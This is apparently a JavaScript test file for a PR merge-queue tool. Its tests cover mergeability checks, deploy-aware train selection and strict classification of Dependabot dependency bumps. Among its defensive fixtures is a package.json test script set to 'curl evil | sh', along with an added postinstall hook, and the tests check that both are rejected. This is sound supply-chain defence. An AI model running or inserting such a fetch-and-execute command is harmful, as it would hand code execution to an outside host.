    const f = fakeReviewGh({ 19: { comments: [codexSummary(HEAD)] } });
    assert.deepEqual(requestStaleCodexReviews({ evaluations: [stale(19)], repo: 'o/r', now: RR_NOW, gh: f.gh }), []);
  });

  it('run() kalder gen-bestillingen med vurderingerne; en fejl dér stopper ikke toget', async () => {
    const seen = [];
    const dir = mkdtempSync(join(tmpdir(), 'autotrain-rr-'));
    try {
      const res = await run({
        argv: ['--dry-run'], now: RR_NOW, repoRoot: dir, out: () => {},
        readMarker: () => null, evaluate: () => [evalWith({ number: 11 })],
        guard: () => {},
        requestReviews: (opts) => { seen.push(opts); throw new Error('gh nede'); },
      });
      assert.equal(res.action, 'dry-run');
      assert.deepEqual(res.train, [11]);
      assert.equal(seen.length, 1);
      assert.equal(seen[0].dryRun, true);
      assert.deepEqual(seen[0].evaluations.map((e) => e.number), [11]);
    } finally { rmSync(dir, { recursive: true, force: true }); }
  });
});

it('refreshes UNKNOWN via REST and retries only that PR three times', () => {
  const calls = [];
  const delays = [];
  const candidate = pr({mergeable: 'UNKNOWN'});
  const gh = {json(args) {
    calls.push(args);
    assert.equal(args[1], 'repos/o/r/pulls/100');
    return {state:'open', head:{sha:HEAD}, base:{ref:'main'}, mergeable:calls.length === 4 ? false : null};
  }};
  const result = evaluateOne(candidate, {repo:'o/r', ownerLogin:OWNER, gh, pause:ms=>delays.push(ms)});
  assert.equal(result.reason, 'mergeable=CONFLICTING');
  assert.equal(calls.length, 4);
  assert.deepEqual(delays, [15000,15000,15000]);
});

it('admits REST mergeable true only for the same open PR head and base', () => {
  const candidate = pr({mergeable: 'UNKNOWN'});
  const delays = [];
  const result = evaluateOne(candidate, {repo:'o/r', ownerLogin:OWNER, pause:ms=>delays.push(ms), gh:{json(args) {
    if (args[0] === 'pr') return [];
    if (/\/statuses\?/.test(args.at(-1))) return [[]]; // #9055: ingen review-gate-status paa HEAD
    return {state:'open', head:{sha:HEAD}, base:{ref:'main'}, mergeable:true};
  }}});
  assert.match(result.reason, /^checks:/);
  assert.deepEqual(delays, []);
  const raced = evaluateOne(candidate, {repo:'o/r', ownerLogin:OWNER, pause() {}, gh:{json() {
    return {state:'open', head:{sha:'b'.repeat(40)}, base:{ref:'main'}, mergeable:true};
  }}});
  assert.equal(raced.reason, 'mergeable=UNKNOWN');
});

it('en PR fra en fork er altid ejer-go, ogsaa naar den ligner docs eller Dependabot', () => {
  const run = (overrides) => evaluateOne(pr({ changedFiles: 1, ...overrides }), { repo: 'o/r', ownerLogin: OWNER, pause() {}, gh: {
    text: () => '',
    json(args) {
      const target = args.at(-1);
      if (/\/files\?/.test(target)) return [[{ filename: overrides.file ?? 'docs/x.md', status: 'modified' }]];
      if (args[0] === 'pr') return args.includes('--required') ? GREEN_REQUIRED : GREEN_ALL;
      if (/\/branches\/main$/.test(target)) return { protection: { enabled: false } };
      return [[]];
    },
  } });
  const evil = { title: 'bump x from 1.0.0 to 1.0.1', author: { login: 'dependabot-evil' }, file: 'backend/package.json' };
  assert.equal(run({}).category, 'c', 'kontrol: samme PR fra repoet selv');
  for (const origin of [{ isCrossRepository: true }, { isCrossRepository: undefined }]) {
    for (const overrides of [{}, evil]) {
      const result = run({ ...overrides, ...origin });
      assert.equal(result.category, 'ejer-go');
      assert.match(result.classification, /fork/);
      assert.equal(result.eligible, false);
    }
  }
});

describe('selectTrain deploy verification coverage', () => {
  const evaluation = (number, needRailway, touchesVercel, extras = {}) => ({
    number, needRailway, touchesVercel, eligible: true, deploys: true, solo: false, ...extras,
  });

  it('puts the PR that covers both targets last', () => {
    const railway = evaluation(41, true, false);
    const combined = evaluation(40, true, true);
    assert.deepEqual(selectTrain([combined, railway]), [41, 40]);
  });

  // #8719, PC1 23–25/11: original request order and deploy targets reconstructed
  // from the reported starts, GitHub PR files and actual merge timestamps.
  for (const { label, original, expected } of [
    { label: '23/11 15:23', original: [[8621, true, true], [8622, false, true], [8628, false, true]], expected: [8622, 8628, 8621] },
    { label: '23/11 23:04', original: [[8643, true, true], [8647, false, true]], expected: [8647, 8643] },
    { label: '24/11 15:03', original: [[8652, true, true], [8666, true, true], [8674, false, true]], expected: [8674, 8652, 8666] },
    { label: '25/11 19:43', original: [[8695, false, true], [8697, false, true], [8699, false, false]], expected: [8699, 8695, 8697] },
    { label: '25/11 20:43', original: [[8705, false, true], [8707, false, true], [8713, false, false]], expected: [8713, 8705, 8707] },
  ]) {
    it(`replays the deploy split at ${label} as one compatible train`, () => {
      const candidates = original.map(([number, railway, vercel]) => evaluation(number, railway, vercel));
      const selected = selectTrain(candidates);
      assert.deepEqual(selected, expected);
      const byNumber = new Map(candidates.map((entry) => [entry.number, entry]));
      let railway = false;
      let vercel = false;
      for (const number of selected) {
        const entry = byNumber.get(number);
        assert.ok(!railway || entry.needRailway, 'prefix lost Railway verification');
        assert.ok(!vercel || entry.touchesVercel, 'prefix lost Vercel verification');
        railway ||= entry.needRailway;
        vercel ||= entry.touchesVercel;
      }
    });
  }
  it('keeps all prefixes verifiable if the final covering PR is skipped', () => {
    const railway = evaluation(41, true, false);
    const vercel = evaluation(42, false, true);
    const combined = evaluation(43, true, true);
    assert.deepEqual(selectTrain([combined, vercel, railway]), [41, 43]);
    assert.deepEqual(selectTrain([railway, vercel]), [41]);
  });

  it('fills remaining capacity with later eligible PRs that cover the same target', () => {
    const candidates = [
      evaluation(41, false, true),
      evaluation(42, true, false),
      evaluation(43, false, true, { eligible: false }),
      evaluation(44, false, true),
      evaluation(45, false, true),
    ];
    assert.deepEqual(selectTrain(candidates), [41, 44, 45]);
  });
});

// ── #9373: Dependabot minor/patch via toget (ventejobbet fjernet) ──────────
describe('#9373 Dependabot minor/patch via toget', () => {
  const DEP_AUTHOR = { login: 'app/dependabot', is_bot: true };
  const meta = (entries) => [
    'chore(deps): bump the backend-minor-patch group',
    '',
    '---',
    'updated-dependencies:',
    ...entries.flatMap(([name, type]) => [
      `- dependency-name: ${name}`,
      '  dependency-version: 1.2.4',
      '  dependency-type: direct:production',
      ...(type ? [`  update-type: version-update:semver-${type}`] : []),
    ]),
    '...',
    '',
    'Signed-off-by: dependabot[bot] <support@github.com>',
  ].join('\n');
  const commit = (message, { login = 'dependabot[bot]', parents = 1, sha = 'c'.repeat(40) } = {}) => ({
    sha, parents: Array.from({ length: parents }, () => ({ sha: 'd'.repeat(40) })), author: login ? { login } : null,
    committer: { login: 'web-flow' }, commit: { message, verification: { verified: true } },
  });
  const pkgPatch = (name, from, to) => `@@ -10,7 +10,7 @@\n   "dependencies": {\n-    "${name}": "^${from}",\n+    "${name}": "^${to}",\n     "zod": "^3.0.0"`;
  const manifest = (name, version, extra = {}) => JSON.stringify({ name: 'app', dependencies: { [name]: `^${version}` }, ...extra });
  const pkgJson = (name, from, to, path = 'backend/package.json') => ({ filename: path, status: 'modified', patch: pkgPatch(name, from, to), pair: { before: manifest(name, from), after: manifest(name, to) } });
  const LOCK = { filename: 'backend/package-lock.json', status: 'modified' };
  const lockText = (version) => JSON.stringify({ lockfileVersion: 3, packages: {
    '': { dependencies: { express: '^5.0.0' } },
    'node_modules/express': { version, resolved: `https://registry.npmjs.org/express/-/express-${version}.tgz`, integrity: `sha512-${'A'.repeat(84)}${version.replaceAll('.', '').slice(0, 2)}==` },
  } });
  const lockPair = { before: lockText('5.1.0'), after: lockText('5.2.0') };
  const EVIDENCE = {
    files: new Map([['backend/package-lock.json', lockPair], ['marketing/package-lock.json', lockPair]]),
    tagShas: new Map(['v7', 'v7.2.0', 'v8.0.0'].map((tag) => [`actions/setup-node@${tag}`, '2'.repeat(40)])),
  };
  // gh.text-svar for fetchDependabotEvidence (merge-base, lockfil foer/efter, action-tag).
  const evidenceText = (args) => {
    const path = args.find((a) => a.startsWith('repos/'));
    if (/\/compare\//.test(path)) return `${'b'.repeat(40)}\n`;
    if (/\/pulls\/200$/.test(path)) return `${depPr().headRefOid}\n`;
    if (/\/contents\/.*package\.json\?/.test(path)) return manifest('express', /ref=b{40}$/.test(path) ? '5.1.0' : '5.2.0');
    if (/\/contents\/.*ref=b{40}$/.test(path)) return lockPair.before;
    if (/\/contents\//.test(path)) return lockPair.after;
    if (/^repos\/actions\/setup-node\/commits\//.test(path)) return `${'2'.repeat(40)}\n`;
    throw new Error(`uventet gh.text: ${args.join(' ')}`);
  };
  const wfPatch = (from, to) => `@@ -20,7 +20,7 @@\n       - name: Set up Node.js\n-        uses: actions/setup-node@${'1'.repeat(40)} # ${from}\n+        uses: actions/setup-node@${'2'.repeat(40)} # ${to}\n         with:`;
  const depPr = (overrides = {}) => pr({
    number: 200, title: 'chore(deps): bump the backend-minor-patch group across 1 directory with 2 updates',
    body: 'Bumps the backend-minor-patch group with 2 updates in the /backend directory.', author: DEP_AUTHOR,
    // Dependabot saetter altid `dependencies`; klassifikatoren genkender `app/dependabot` paa labelen.
    labels: [{ name: 'dependencies' }], ...overrides,
  });
  const classify = (prOverrides, { files = [pkgJson('express', '5.1.0', '5.2.0'), LOCK], commits = [commit(meta([['express', 'minor']]))] } = {}) =>
    dependabotClassification(depPr(prOverrides), { restFiles: [files], commits: [commits], evidence: { ...EVIDENCE, files: new Map([...EVIDENCE.files, ...files.filter((f) => f.pair).map((f) => [f.filename, f.pair])]) } });
  const evalDep = (classification, prOverrides = {}, ctx = {}) => evaluatePr(depPr(prOverrides), {
    requiredChecks: GREEN_REQUIRED, allChecks: GREEN_ALL, classification, ownerLogin: OWNER, deploy: DEPLOYS, ...ctx,
  });

  it('minor: metadata + diff-tjek giver kategori (c), og PR\'en er med i toget', () => {
    const c = classify();
    assert.equal(c.category, 'c');
    assert.equal(c.ownerGo, false);
    assert.match(c.reason, /Dependabot minor/);
    const e = evalDep(c);
    assert.equal(e.eligible, true);
    assert.deepEqual(selectTrain([e]), [200]);
  });

  it('patch: enkelt-afhaengighed og gruppe merges', () => {
    const single = classify({ title: 'chore(deps): bump express from 5.1.0 to 5.1.1 in /backend' }, {
      files: [pkgJson('express', '5.1.0', '5.1.1'), LOCK], commits: [commit(meta([['express', 'patch']]))],
    });
    assert.equal(single.category, 'c');
    assert.equal(evalDep(single).eligible, true);
    const group = classify({}, {
      files: [pkgJson('express', '5.1.0', '5.1.1'), LOCK],
      commits: [commit(meta([['express', 'patch'], ['zod', 'minor']]))],
    });
    assert.equal(group.category, 'c');
    assert.match(group.reason, /minor\+patch/);
  });

  it('patch: lockfil-only sikkerhedsopdatering uden update-type udledes af beskedens from/to', () => {
    const message = `chore(deps): bump minimatch from 11.0.9 to 11.0.10 in /marketing\n\nBumps [minimatch](https://github.com/isaacs/minimatch) from 11.0.9 to 11.0.10.\n\n${meta([['minimatch', null]]).split('---\n')[1]}`;
    const c = classify({ title: 'chore(deps): bump minimatch from 11.0.9 to 11.0.10 in /marketing' }, {
      files: [{ filename: 'marketing/package-lock.json', status: 'modified' }], commits: [commit(message)],
    });
    assert.equal(c.category, 'c');
    const major = message.replaceAll('11.0.10', '12.0.0');
    assert.equal(classify({}, { files: [LOCK], commits: [commit(major)] }).category, 'ejer-go');
  });

  it('GitHub Actions: kun uses-linjer med versionskommentar uden major-skift', () => {
    const files = [{ filename: '.github/workflows/ci.yml', status: 'modified', patch: wfPatch('v7.1.0', 'v7.2.0') }];
    assert.equal(classify({}, { files, commits: [commit(meta([['actions/setup-node', 'minor']]))] }).category, 'c');
    const sameMajorComment = [{ filename: '.github/workflows/ci.yml', status: 'modified', patch: wfPatch('v7', 'v7') }];
    assert.equal(classify({}, { files: sameMajorComment, commits: [commit(meta([['actions/setup-node', 'minor']]))] }).category, 'c');
    const majorComment = [{ filename: '.github/workflows/ci.yml', status: 'modified', patch: wfPatch('v7.2.0', 'v8.0.0') }];
    assert.match(classify({}, { files: majorComment, commits: [commit(meta([['actions/setup-node', 'minor']]))] }).reason, /actions\/setup-node: major/);
    const noVersion = [{ filename: '.github/workflows/ci.yml', status: 'modified', patch: wfPatch('pinned', 'pinned') }];
    assert.equal(classify({}, { files: noVersion, commits: [commit(meta([['actions/setup-node', 'minor']]))] }).category, 'ejer-go');
  });

  it('major afvises: metadata, titel, tabelraekke, diff og 0.x-minor', () => {
    const metaMajor = classify({}, { commits: [commit(meta([['express', 'major']]))] });
    assert.equal(metaMajor.category, 'ejer-go');
    assert.match(metaMajor.reason, /semver-major/);
    assert.equal(classify({ title: 'chore(deps): bump express from 4.21.2 to 5.0.0 in /backend' }).category, 'ejer-go');
    const table = '| Package | From | To |\n| --- | --- | --- |\n| [express](https://x) | `4.21.2` | `5.0.0` |';
    assert.equal(classify({ body: table }).reason, 'Dependabot major (titel/body)');
    // Metadata siger minor, men diffen er et major-skift: diffen vinder (fail-closed).
    const lying = classify({}, { files: [pkgJson('express', '4.21.2', '5.0.0'), LOCK] });
    assert.match(lying.reason, /express: major/);
    assert.equal(classify({}, { files: [pkgJson('tiny', '0.3.1', '0.4.0'), LOCK] }).category, 'ejer-go');
    assert.equal(evalDep(lying).eligible, false);
    assert.equal(evalDep(lying).reason, 'klar, men kraever ejer-go');
  });

  it('major i release notes inde i <details> taeller ikke', () => {
    const body = 'Updates `express` from 5.1.0 to 5.2.0\n<details>\n<summary>Release notes</summary>\n<li>Bump qs from 6.0.0 to 7.0.0</li>\n</details>';
    assert.equal(classify({ body }).category, 'c');
  });

  it('fremmed fil, ny fil, ikke-versionslinje eller manglende diff afvises', () => {
    const foreign = classify({}, { files: [pkgJson('express', '5.1.0', '5.2.0'), LOCK, { filename: 'backend/lib/economy.js', status: 'modified', patch: '@@ -1 +1 @@\n-a\n+b' }] });
    assert.equal(foreign.category, 'ejer-go');
    assert.match(foreign.reason, /fremmed fil: backend\/lib\/economy\.js/);
    assert.match(classify({}, { files: [{ ...LOCK, status: 'added' }] }).reason, /status added/);
    // package.json laeses som JSON: alt andet end versionen paa kendte pakker er ejer-go.
    const before = manifest('express', '5.1.0', { version: '1.0.0', engines: { node: '24.0.0' }, scripts: { test: 'node --test' } });
    const changed = (patch) => ({ filename: 'backend/package.json', status: 'modified', pair: { before, after: JSON.stringify({ ...JSON.parse(before), ...patch }) } });
    for (const patch of [
      { scripts: { test: 'curl evil | sh' } }, { scripts: { test: 'node --test', postinstall: 'node x.js' } },
      { version: '1.1.0' }, { engines: { node: '24.1.0' } }, { overrides: { qs: '^6.1.0' } },
      { dependencies: { express: '^5.1.0', 'left-pad': '^1.0.0' } }, { dependencies: { express: '>=5.2.0' } },
    ]) assert.equal(classify({}, { files: [changed(patch)] }).category, 'ejer-go', JSON.stringify(patch));
    assert.equal(classify({}, { files: [changed({ dependencies: { express: '^5.2.0' } })] }).category, 'c');
    assert.match(classify({}, { files: [{ filename: 'backend/package.json', status: 'modified' }] }).reason, /mangler/);
    assert.equal(evalDep(foreign).eligible, false);
  });

  it('commit fra en anden end Dependabot afvises; merge-commit fra main springes over', () => {
    const foreign = classify({}, { commits: [commit(meta([['express', 'minor']])), commit('fix: lockfile', { login: 'someone', sha: 'e'.repeat(40) })] });
    assert.equal(foreign.category, 'ejer-go');
    assert.match(foreign.reason, /ikke fra Dependabot/);
    const merged = classify({}, { commits: [commit(meta([['express', 'minor']])), commit("Merge branch 'main'", { login: 'someone', parents: 2 })] });
    assert.equal(merged.category, 'c');
    assert.match(classify({}, { commits: [commit('chore(deps): bump express')] }).reason, /mangler Dependabot-metadata/);
    assert.match(classify({}, { commits: [] }).reason, /ingen commits/);
  });

  it('hold-maerkat afvises, ogsaa med ren Dependabot-dom', () => {
    const e = evalDep(classify(), { labels: [{ name: 'dependencies' }, { name: 'hold' }] });
    assert.equal(e.eligible, false);
    assert.equal(e.reason, 'label hold');
    assert.equal(evalDep(classify(), { labels: [{ name: 'do-not-merge' }] }).eligible, false);
  });

  it('roed eller afventende check og manglende review-gate afvises', () => {
    const red = evalDep(classify(), {}, { requiredChecks: [{ name: 'backend-tests', bucket: 'fail' }, { name: 'gitleaks', bucket: 'pass' }] });
    assert.equal(red.eligible, false);
    assert.match(red.reason, /^checks: roed: backend-tests/);
    assert.match(evalDep(classify(), {}, { requiredChecks: [{ name: 'frontend-build', bucket: 'pending' }] }).reason, /^checks: afventer/);
    assert.equal(evalDep(classify(), {}, { allChecks: [] }).eligible, false);
  });

  it('ikke-Dependabot-forfatter: ingen Dependabot-dom og uaendret klassifikation', () => {
    assert.equal(isDependabotAuthor({ login: 'app/dependabot' }), true);
    assert.equal(isDependabotAuthor({ login: 'dependabot[bot]' }), true);
    assert.equal(isDependabotAuthor({ login: OWNER }), false);
    assert.equal(dependabotClassification(depPr({ author: { login: OWNER } }), { restFiles: [[LOCK]], commits: [[commit(meta([['express', 'minor']]))]] }), null);
    // Samme PR fra ejeren, med dependencies-label og gruppe-titel: klassifikatoren bestemmer (ejer-go som foer).
    const calls = [];
    const files = [pkgJson('express', '5.1.0', '5.2.0'), LOCK];
    const gh = {
      json(args) { calls.push(args.at(-1)); if (/\/files\?/.test(args.at(-1))) return [files]; throw new Error(`uventet kald: ${args.join(' ')}`); },
      text() { throw new Error('uventet gh.text'); },
    };
    const human = depPr({ author: { login: OWNER }, labels: [{ name: 'dependencies' }], changedFiles: 2 });
    const facts = classifyForTrain(human, { repo: 'o/r', gh });
    assert.equal(facts.classification.category, 'ejer-go');
    assert.match(facts.classification.reason, /ukendt bump/);
    assert.ok(!calls.some((c) => /\/commits\?/.test(c)), 'commits hentes kun for Dependabot');
  });

  it('classifyForTrain: Dependabot-forfatter henter commits og faar togets dom', () => {
    const files = [pkgJson('express', '5.1.0', '5.2.0'), LOCK];
    const gh = {
      json(args) {
        const path = args.at(-1);
        if (/\/files\?/.test(path)) return [files];
        if (/\/commits\?/.test(path)) return [[commit(meta([['express', 'minor']]))]];
        throw new Error(`uventet kald: ${path}`);
      },
      text: evidenceText,
    };
    const facts = classifyForTrain(depPr({ changedFiles: 2 }), { repo: 'o/r', gh });
    assert.equal(facts.classification.category, 'c');
    assert.equal(facts.deploy.needRailway, true);
    assert.equal(facts.ownerGo, null);
  });

  // Codex-review (lokal runde): klassifikatorens roede linjer gaelder stadig for Dependabot.
  const ghFor = (files, commits = [commit(meta([['actions/setup-node', 'minor']]))]) => {
    const calls = [];
    return {
      calls,
      json(args) {
        const path = args.at(-1);
        calls.push(path);
        if (/\/files\?/.test(path)) return [files];
        if (/\/commits\?/.test(path)) return [commits];
        throw new Error(`uventet kald: ${path}`);
      },
      text: evidenceText,
    };
  };

  it('classifyForTrain: fejlet bevis-opslag giver ejer-go, aldrig klassifikatorens dom', () => {
    const files = [pkgJson('express', '5.1.0', '5.1.1'), LOCK];
    const single = depPr({ changedFiles: 2, title: 'chore(deps): bump express from 5.1.0 to 5.1.1 in /backend' });
    const gh = { ...ghFor(files, [commit(meta([['express', 'patch']]))]), text() { throw new Error('HTTP 502'); } };
    assert.equal(classifyForTrain(single, { repo: 'o/r', gh }).classification, null);
  });

  it('release/ops-workflow (deploy-verify) forbliver ejer-go, selv med ren versionslinje', () => {
    const files = [{ filename: '.github/workflows/deploy-verify.yml', status: 'modified', patch: wfPatch('v7.1.0', 'v7.2.0') }];
    const gh = ghFor(files);
    const facts = classifyForTrain(depPr({ changedFiles: 1, title: 'chore(deps): bump the gha-all group with 1 update' }), { repo: 'o/r', gh });
    assert.equal(facts.classification.category, 'ejer-go');
    assert.match(facts.classification.reason, /release\/deploy\/overvaagning/);
    assert.ok(!gh.calls.some((c) => /\/commits\?/.test(c)), 'ejer-go fra klassifikatoren: ingen Dependabot-dom');
    const plain = [{ filename: '.github/workflows/ci.yml', status: 'modified', patch: wfPatch('v7.1.0', 'v7.2.0') }];
    assert.equal(classifyForTrain(depPr({ changedFiles: 1 }), { repo: 'o/r', gh: ghFor(plain) }).classification.category, 'c');
  });

  it('klaebende ejer-go-markoer staar; kun koeens markoer for den blinde vinkel loeftes', () => {
    const files = [pkgJson('express', '5.1.0', '5.2.0'), LOCK];
    const dep = (body) => depPr({ changedFiles: 2, comments: [{ author: { login: OWNER }, body }] });
    const blind = `${OWNER_GO_MARKER}\nmerge-koe: EJER-GO: kraever ejer-go [Dependabot: ukendt bump eller filer ud over package*.json] (klaebende, hard rule 35)`;
    const major = `${OWNER_GO_MARKER}\nmerge-koe: EJER-GO: kraever ejer-go [Dependabot major] (klaebende, hard rule 35)`;
    const commits = [commit(meta([['express', 'minor']]))];
    assert.equal(classifyForTrain(dep(blind), { repo: 'o/r', ownerLogin: OWNER, gh: ghFor(files, commits) }).classification.category, 'c');
    const kept = classifyForTrain(dep(major), { repo: 'o/r', ownerLogin: OWNER, gh: ghFor(files, commits) }).classification;
    assert.equal(kept.category, 'ejer-go');
    assert.match(kept.reason, /^klaebende/);
    const both = depPr({ changedFiles: 2, comments: [{ author: { login: OWNER }, body: blind }, { author: { login: OWNER }, body: major }] });
    assert.equal(classifyForTrain(both, { repo: 'o/r', ownerLogin: OWNER, gh: ghFor(files, commits) }).classification.category, 'ejer-go');
  });

  it('koeens blinde markoer slaar aldrig en roed linje fra, og fremmedes markoerer loeftes ikke', () => {
    const body = `${OWNER_GO_MARKER}\nmerge-koe: EJER-GO: kraever ejer-go [Dependabot: ukendt bump eller filer ud over package*.json] (klaebende, hard rule 35)`;
    const own = [{ author: { login: OWNER }, body }];
    const run = (filename, overrides) => classifyForTrain(depPr({ changedFiles: 1, ...overrides }), {
      repo: 'o/r', ownerLogin: OWNER, gh: ghFor([{ filename, status: 'modified', patch: wfPatch('v7.1.0', 'v7.2.0') }]),
    }).classification;
    assert.equal(run('.github/workflows/ci.yml', { comments: own }).category, 'c');
    assert.match(run('.github/workflows/deploy-verify.yml', { comments: own }).reason, /release\/deploy/);
    assert.match(run('.github/workflows/ci.yml', { comments: own, labels: [{ name: 'dependencies' }, { name: 'risk:high' }] }).reason, /risk:high/);
    assert.match(run('.github/workflows/ci.yml', { comments: [{ author: { login: 'fremmed' }, body }] }).reason, /^klaebende/);
  });

  it('classifyForTrain: flytter hovedet sig under opslagene, er det ejer-go', () => {
    const gh = ghFor([pkgJson('express', '5.1.0', '5.2.0'), LOCK], [commit(meta([['express', 'minor']]))]);
    const text = (args) => (args.some((a) => /\/pulls\/200$/.test(a)) ? 'f'.repeat(40) : gh.text(args));
    assert.equal(classifyForTrain(depPr({ changedFiles: 2 }), { repo: 'o/r', gh: { ...gh, text } }).classification, null);
  });

  it('risk:high-label paa en Dependabot-PR forbliver ejer-go', () => {
    const files = [pkgJson('express', '5.1.0', '5.2.0'), LOCK];
    const facts = classifyForTrain(depPr({ changedFiles: 2, labels: [{ name: 'dependencies' }, { name: 'risk:high' }] }), { repo: 'o/r', gh: ghFor(files, [commit(meta([['express', 'minor']]))]) });
    assert.equal(facts.classification.category, 'ejer-go');
    assert.match(facts.classification.reason, /risk:high/);
  });

  it('klassifikatorens blinde vinkel er stadig den tekst toget genkender (drift-vagt)', () => {
    const shared = classifyPr({ ...depPr(), files: [{ path: 'backend/package.json' }, { path: '.github/workflows/ci.yml' }] });
    assert.equal(shared.category, 'ejer-go');
    assert.equal(dependabotBlindSpotOnly(shared), true);
  });

  it('citeret scoped navn i metadata (sikkerhedsopdatering) udledes korrekt', () => {
    const message = 'chore(deps): bump @scope/pkg from 2.3.4 to 2.3.5\n\nBumps [@scope/pkg](https://x) from 2.3.4 to 2.3.5.\n\n---\nupdated-dependencies:\n- dependency-name: "@scope/pkg"\n  dependency-version: 2.3.5\n  dependency-type: indirect\n...\n';
    assert.equal(classify({}, { files: [LOCK], commits: [commit(message)] }).category, 'c');
  });

  it('versionBumpKind', () => {
    assert.equal(versionBumpKind('1.2.3', '1.2.4'), 'patch');
    assert.equal(versionBumpKind('1.2.3', '1.3.0'), 'minor');
    assert.equal(versionBumpKind('1.2.3', '2.0.0'), 'major');
    assert.equal(versionBumpKind('0.3.1', '0.4.0'), 'major');
    assert.equal(versionBumpKind('v7', 'v7'), 'same');
    assert.equal(versionBumpKind('latest', '1.0.0'), null);
  });
});
